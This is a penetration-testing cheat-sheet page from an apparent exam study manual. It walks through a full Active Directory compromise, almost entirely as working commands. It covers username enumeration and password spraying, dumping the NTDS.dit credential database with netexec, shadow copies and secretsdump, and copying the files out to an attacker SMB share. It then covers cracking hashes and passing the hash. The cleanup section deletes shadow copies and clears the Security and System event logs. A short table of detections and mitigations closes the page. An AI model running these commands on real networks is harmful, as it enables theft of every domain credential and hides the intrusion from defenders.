# 🏰 12_NTDS
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

 NTDS.dit Extraction & Domain Compromise

> [!TLDR]
> **WHEN:** You have obtained Domain Admin, Backup Operator, or equivalent high-privileged access to a Domain Controller.
>
> **FLOW:** OSINT → USERNAME ENUMERATION → PASSWORD ATTACK → EXTRACT NTDS.dit (NetExec / VSS / SecretsDump) → CRACK OR PtH
>
> **PRIMARY CHECKS:** `netexec ... -M ntdsutil`, `vssadmin`, `impacket-secretsdump`, `hashcat -m 1000`, `evil-winrm -H`
>
> **GOAL:** Extract the Active Directory database (`NTDS.dit`) and `SYSTEM` hive to obtain every domain user's password hash, enabling complete domain compromise via offline cracking or Pass-the-Hash.

---

## 🎯 OBJECTIVE

Systematically extract the `NTDS.dit` file and associated registry hives from a Domain Controller. This file is the "holy grail" of Active Directory, containing all domain credentials, Kerberos keys, group memberships, and schema data. Capturing this file guarantees potential compromise of every account in the domain.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Discover domain name and basic info
netexec smb 172.16.5.25

# Enumerate valid usernames (avoids lockouts)
./kerbrute userenum -d inlanefreight.local.local --dc 172.16.5.25 usernames.txt
```

## Manual

### OSINT & Username Generation
Before attacking, identify real employee names to build a highly targeted wordlist.
```bash
# 1. OSINT Gathering (LinkedIn, Google Dorking)
# "@inlanefreight.com" site:linkedin.com
# "inlanefreight.com filetype:pdf"

# 2. Generate username variations (e.g., for "John Marston")
git clone https://github.com/urbanadventurer/username-anarchy.git
./username-anarchy John Marston > usernames.txt

# 3. Manual refinement
cat > usernames.txt << EOF
jmarston
john.marston
cjohnson
jstapleton
EOF
```

> [!CHECK]  
> **Look for:**
> - Valid domain name (e.g., `ILF.local`) from `netexec` or Kerbrute output.
> - Confirmed valid usernames (`[+] VALID USERNAME`) before attempting password attacks.
> - High-value targets (IT Directors, Finance, Sysadmins) for targeted brute-forcing.

---

# 🧭 02 — DECISION TREE

```text
                     TARGETING ACTIVE DIRECTORY
                          │
                          ▼
                 Gather OSINT & Generate Usernames
                          │
                          ▼
                 Validate Usernames (Kerbrute)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Password Attack   Refine OSINT / Userlist
              (Spray or Brute)        │
                    │                 ▼
                    ▼           Fallback to other
              Valid Creds?         vectors
                    │
                   YES
                    │
                    ▼
              Elevate to Domain Admin / 
              Backup Operator / DCSync Rights
                    │
                    ▼
              Extract NTDS.dit
              (NetExec ntdsutil / VSS / SecretsDump)
                    │
                    ▼
              Process Hashes (Crack or PtH)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Password Attacks (Pre-Extraction)

> [!WHEN]  
> You have a list of valid usernames and need to obtain initial privileged access.

### EXPLOIT (Password Spraying)
```bash
# NetExec: Test one password against all users (avoids lockouts)
netexec smb 172.16.5.25 -u usernames.txt -p 'Winter2024!' --continue-on-success -d ILF.local

# Kerbrute: Brute force a specific high-value user
./kerbrute bruteuser -d ILF.local --dc 172.16.5.25 /usr/share/wordlists/fasttrack.txt jmarston
```

---

## Attack Vector 2 — Automated NTDS Extraction (NetExec)

> [!WHEN]  
> You have Domain Admin credentials and want the fastest, most reliable extraction method.

### EXPLOIT
```bash
# Method A: Using the ntdsutil module (Recommended)
netexec smb 172.16.5.25 -u jmarston -p 'P@ssword!' -d ILF.local -M ntdsutil

# Method B: Direct --ntds flag
netexec smb 172.16.5.25 -u jmarston -p 'P@ssword!' -d ILF.local --ntds
```
*Expected Output:* Dumps all domain hashes directly to your terminal and saves them to `~/.nxc/logs/.../ntds.dit`.

---

## Attack Vector 3 — Manual VSS (Volume Shadow Copy) Extraction

> [!WHEN]  
> Automated tools are blocked by EDR, or you need to manually stage the files for exfiltration.

### EXPLOIT
```powershell
# 1. Connect via Evil-WinRM
evil-winrm -i 172.16.5.25 -u jmarston -p 'P@ssword!'

# 2. Create a Volume Shadow Copy of C:
vssadmin CREATE SHADOW /For=C:
# Note the output: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyX

# 3. Copy NTDS.dit and SYSTEM hive to a staging directory
mkdir C:\temp
cmd.exe /c copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyX\Windows\NTDS\NTDS.dit" C:\temp\NTDS.dit
cmd.exe /c copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyX\Windows\System32\config\SYSTEM" C:\temp\SYSTEM

# 4. Exfiltrate via SMB (On Attack Machine)
sudo impacket-smbserver -smb2support CompData /tmp/exfil/

# 5. Exfiltrate via SMB (On Target)
cmd.exe /c move C:\temp\NTDS.dit \\172.16.5.200\CompData
cmd.exe /c move C:\temp\SYSTEM \\172.16.5.200\CompData
```

---

## Attack Vector 4 — Impacket SecretsDump

> [!WHEN]  
> You prefer Python-based tooling or need to process locally staged files.

### EXPLOIT
```bash
# Remote Extraction (Requires DA or DCSync rights)
impacket-secretsdump ILF.local/jmarston:'P@ssword!'@172.16.5.25 -just-dc-ntlm

# Local Extraction (If you manually copied the files)
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
```

---

# 🧪 04 — VERIFICATION

After extraction, you must process the hashes to gain actionable access.

### Hash Cracking
```bash
# 1. Extract Jennifer Stapleton's NT hash (4th field)
# Format: username:RID:LM_hash:NT_hash:::
# jstapleton:1134:aad3b435b51404eeaad3b435b51404ee:161cff084477fe596a5db81874498a24:::
echo "161cff084477fe596a5db81874498a24" > jstapleton_hash.txt

# 2. Crack with Hashcat (Mode 1000 = NTLM)
hashcat -m 1000 jstapleton_hash.txt /usr/share/wordlists/rockyou.txt
# Result: Winter2008

# 3. Bulk Processing
grep ":::" ntds_dump.txt | cut -d: -f4 > all_nt_hashes.txt
hashcat -m 1000 all_nt_hashes.txt /usr/share/wordlists/rockyou.txt
```

### Pass-the-Hash (When Cracking Fails)
```bash
# Evil-WinRM
evil-winrm -i 172.16.5.25 -u Administrator -H 64f12cddaa88057e06a81b54e73b949b

# Impacket PsExec
impacket-psexec -hashes :64f12cddaa88057e06a81b54e73b949b Administrator@172.16.5.25

# NetExec Network Spray
netexec smb 10.129.202.0/24 -u Administrator -H 64f12cddaa88057e06a81b54e73b949b
```

> [!SUCCESS]  
> You have successfully cracked a domain password or established a Pass-the-Hash session as a high-privileged user, confirming total domain compromise.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> NTDS extraction is a high-severity event. EDRs heavily monitor `vssadmin`, `ntdsutil`, and `secretsdump` behaviors.

### Action
```cmd
# 1. Delete Volume Shadow Copies (if used)
vssadmin delete shadows /For=C: /Quiet

# 2. Remove staged files on the DC
del C:\temp\NTDS.dit
del C:\temp\SYSTEM
rmdir C:\temp

# 3. Clear Event Logs (if scoped and permitted)
wevtutil cl Security
wevtutil cl System
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
NTDS.dit ATTACK WORKFLOW
│
├── 1. OSINT: Find real names (LinkedIn, Website)
├── 2. Userenum: Validate with Kerbrute (avoid lockouts)
├── 3. Password Attack: Spray or Brute (NetExec / Kerbrute)
├── 4. Elevate: Gain DA, Backup Operator, or DCSync rights
├── 5. Extract: 
│      ├── Fast: netexec ... -M ntdsutil
│      ├── Manual: vssadmin + copy + smbserver
│      └── Python: impacket-secretsdump
├── 6. Process: hashcat -m 1000 OR Pass-the-Hash
└── 7. Cleanup: Delete shadows, remove files, clear logs
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Domain Discovery | `netexec smb 172.16.5.25` |
| Username Validation | `./kerbrute userenum -d DOM.local --dc 172.16.5.25 users.txt` |
| Password Spray | `netexec smb 172.16.5.25 -u users.txt -p 'Pass123!' --continue-on-success` |
| Auto NTDS Extract | `netexec smb 172.16.5.25 -u user -p pass -d DOM -M ntdsutil` |
| Manual VSS Create | `vssadmin CREATE SHADOW /For=C:` |
| Remote SecretsDump | `impacket-secretsdump DOM/user:pass@172.16.5.25 -just-dc-ntlm` |
| Local SecretsDump | `impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL` |
| Extract NT Hashes | `grep ":::" dump.txt \| cut -d: -f4 > hashes.txt` |
| Hashcat NTLM | `hashcat -m 1000 hashes.txt rockyou.txt` |
| Pass-the-Hash | `evil-winrm -i 172.16.5.25 -u Admin -H <NT_HASH>` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Kerbrute Userenum | High volume of Event ID 4768 (TGT Request) with rapid failures | Implement account lockout policies; monitor for anomalous TGT request rates. |
| Password Spraying | Event ID 4625 (Failed Logon) across multiple usernames from single IP | Enforce MFA; deploy conditional access policies; use Azure AD Password Protection. |
| VSS / ntdsutil | Sysmon Event ID 1 (Process Creation) for `vssadmin`, `ntdsutil`, `esentutl` | Restrict execution of backup utilities to dedicated backup service accounts only. |
| SecretsDump | Network signatures (SMB/RPC to DC); EDR hooks on `lsass.exe` or `ntds.dit` reads | Enable Credential Guard; restrict DCSync rights to the DC machine account only. |
| Pass-the-Hash | Event ID 4624 (Logon Type 3 or 9) with NTLM authentication | Disable NTLMv1/v2 network-wide; enforce Kerberos; implement LAPS for local admins. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **NTDS.dit is the crown jewels of Active Directory.** If you can extract this file, you own the domain. However, extraction is noisy. Always prioritize **username enumeration** before password attacks to avoid triggering account lockouts. When extracting, `netexec -M ntdsutil` is the fastest path, but mastering manual **VSS extraction** is critical for evading basic EDR heuristics that flag automated tooling. If hashes resist cracking, **Pass-the-Hash** is your immediate fallback for lateral movement.

> [!TLDR]  
> **1. OSINT → 2. Kerbrute Userenum → 3. Password Spray → 4. Elevate to DA → 5. Extract NTDS (NetExec/VSS) → 6. Crack or PtH.**

---


---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🔄 20_DCSync]] · [[🐈 09_Hashcat]]
